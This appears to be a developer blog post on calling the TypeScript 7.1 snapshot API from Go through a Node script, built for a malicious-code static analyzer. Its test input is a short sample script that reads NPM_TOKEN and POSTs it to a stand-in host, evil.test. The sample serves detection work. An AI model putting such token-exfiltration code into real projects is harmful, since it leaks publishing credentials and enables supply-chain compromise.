---
title: "Calling TypeScript 7.1 API from Go using a Node script"
slug: "calling-typescript-from-go"
date: 2026-12-31T18:00:00+09:00
lastmod: 2026-12-31T18:00:00+09:00
draft: false
description: "For a project I've been building during the holidays, I wanted to call TypeScript API from Go. In this post, I'll be talking about the available options to achieve this and how to do it with a small Node script."
tags: ["TypeScript", "Go"]
image: ""
---

## Why would you want to do this?

During the holidays, I've been working on a small static analyzer for TypeScript, specifically for malicious code detection.

I wanted a simple way to get the calls and symbols of a TypeScript program from my static analyzer in Go.

TypeScript 7.1's new API, released officially on December 17, 2026, introduced the concept of snapshots[^ts71].
To put it in plain words, a snapshot is a saved copy of what a TypeScript application looks like at a specific moment in time, including its syntax trees and types.
This is available through the `typescript/sync` API, which is responsible for communicating with the compiler.

Therefore, I had in mind to call this API from my Go program instead of writing another parser.

## What currently exists

The state of calling TypeScript from Go is still a bit complicated.

In July 2026, TypeScript 7.0 was released with its compiler rewritten from TypeScript to Go, which brought a 10x performance increase at the same time[^ts70]. However, the API communicating with the compiler is still shipped for TypeScript and JavaScript only. The compiler's Go packages are marked as `internal`, meaning that Go refuses to compile a program that imports them from another project (and you probably shouldn't try to do that).

So, the main options I identified were:

1. Run `tsc` from Go. This is the simplest approach, but it only tells us whether the code has errors, not which functions it calls or where they come from.
2. Run a Node (or Deno, or Bun) script alongside my Go application and exchange JSON messages with it. I have to manage a separate process, but I can use the official API.
3. Use a third-party library. I found a library called MetaCall[^metacall], a runtime that lets Go call a JavaScript function directly.

I first tried MetaCall because I was curious about it, but noticed the latest Go package doesn't compile with MetaCall 0.9.20, the latest version available for macOS.

So, I decided to go with the second approach.

## Using a Node script

You need Go, and Node 24 or later. First, install TypeScript and create the Go module:

```sh
npm install typescript@7.1.2
go mod init analyzer
```

For the script, I took the snapshot example from the TypeScript API docs[^docs] and tweaked it a little bit. It lists every call in a file, and where the called function is declared:

```js
// analyze.mjs
// .mjs tells Node that this is an ES module, so we can use import
import { basename } from "node:path";
import { createInterface } from "node:readline";
import { API } from "typescript/sync";
import { isCallExpression } from "typescript/ast/is";

using api = new API();

// here, I mostly stuck to the example in the API docs
function analyze(file) {
  using snapshot = api.createSnapshot({
    createPrograms: [{ rootFiles: [file], compilerOptions: { allowJs: true } }],
  });
  const program = snapshot.operation.createdPrograms[0];
  const { checker } = program.getProject();
  const source = program.getSourceFile(file);
  if (!source) throw new Error("file not found");

  const calls = [];
  source.forEachChild(function visit(node) {
    if (isCallExpression(node)) {
      const symbol = checker.getSymbolAtLocation(node.expression);
      const origin = symbol?.declarations[0]?.path ?? "unknown";
      calls.push({ name: node.expression.getText(), origin: basename(origin) });
    }
    node.forEachChild(visit);
  });
  return calls;
}

// read one file path per line, and answer each with one line of JSON
for await (const line of createInterface({ input: process.stdin })) {
  try {
    console.log(JSON.stringify({ calls: analyze(JSON.parse(line)) }));
  } catch (error) {
    console.log(JSON.stringify({ error: error.message }));
  }
}
```

Then, the Go program starts the script, sends it the files to analyze one by one, and reads the results:

```go
// main.go
package main

import (
	"encoding/json"
	"fmt"
	"log"
	"os"
	"os/exec"
)

type Result struct {
	Calls []struct{ Name, Origin string }
	Error string
}

func main() {
	// start the script once, and keep it running
	node := exec.Command("node", "analyze.mjs")
	node.Stderr = os.Stderr
	stdin, err := node.StdinPipe()
	if err != nil {
		log.Fatal(err)
	}
	stdout, err := node.StdoutPipe()
	if err != nil {
		log.Fatal(err)
	}
	if err := node.Start(); err != nil {
		log.Fatal(err)
	}

	requests, results := json.NewEncoder(stdin), json.NewDecoder(stdout)
	for _, file := range os.Args[1:] {
		// send a file path, then wait for its result
		if err := requests.Encode(file); err != nil {
			log.Fatal(err)
		}
		var result Result
		if err := results.Decode(&result); err != nil {
			log.Fatal(err)
		}
		if result.Error != "" {
			log.Fatalf("%s: %s", file, result.Error)
		}
		for _, call := range result.Calls {
			fmt.Printf("%s: %s\n", call.Name, call.Origin)
		}
	}

	// closing stdin tells the script to stop
	stdin.Close()
	if err := node.Wait(); err != nil {
		log.Fatal(err)
	}
}
```

Let's try it on this sample file (supposed to be a malicious script):

```js
// index.js
const token = process.env.NPM_TOKEN;
send(btoa(token));

function send(data) {
  fetch("https://evil.test", { method: "POST", body: data });
}
```

With the three files in the same folder, run the program:

```sh
go run . index.js
```

It prints:

```
send: index.js
btoa: lib.dom.d.ts
fetch: lib.dom.d.ts
```

`send` is declared in the file itself, while `btoa` and `fetch` are built-in functions that TypeScript declares in `lib.dom.d.ts`. For now, this only lists the calls. Compared to simply building a parser, I'm able to see that this is the real `fetch`, and not just a function or variable that shares the same name.

The script keeps running between files, so Node and TypeScript only have to start once. And if something goes wrong in the script, the Go program gets an actual error (small caveat: for a file with broken syntax, TypeScript will still return the calls it could find without throwing an error).

In the end, Go calls JavaScript, which calls a compiler written in Go. It's a bit of a detour, but it works.

I might go with a different approach in the future if I find more limitations as I go on. MetaCall didn't make it into my analyzer, but it was nice to explore something a little bit niche, which is why I still mentioned it in this post.

[^ts71]: Microsoft, [Announcing TypeScript 7.1](https://devblogs.microsoft.com/typescript/announcing-typescript-7-1/)

[^ts70]: Microsoft, [Announcing TypeScript 7.0](https://devblogs.microsoft.com/typescript/announcing-typescript-7-0/)

[^metacall]: MetaCall, [metacall/core](https://github.com/metacall/core)

[^docs]: Microsoft, [Understanding the TypeScript 7 API](https://github.com/microsoft/TypeScript/blob/eb2510fad3728ceac7a3359cc56fe76e36e12d39/packages/typescript/docs/API.md#snapshots-and-resource-management)
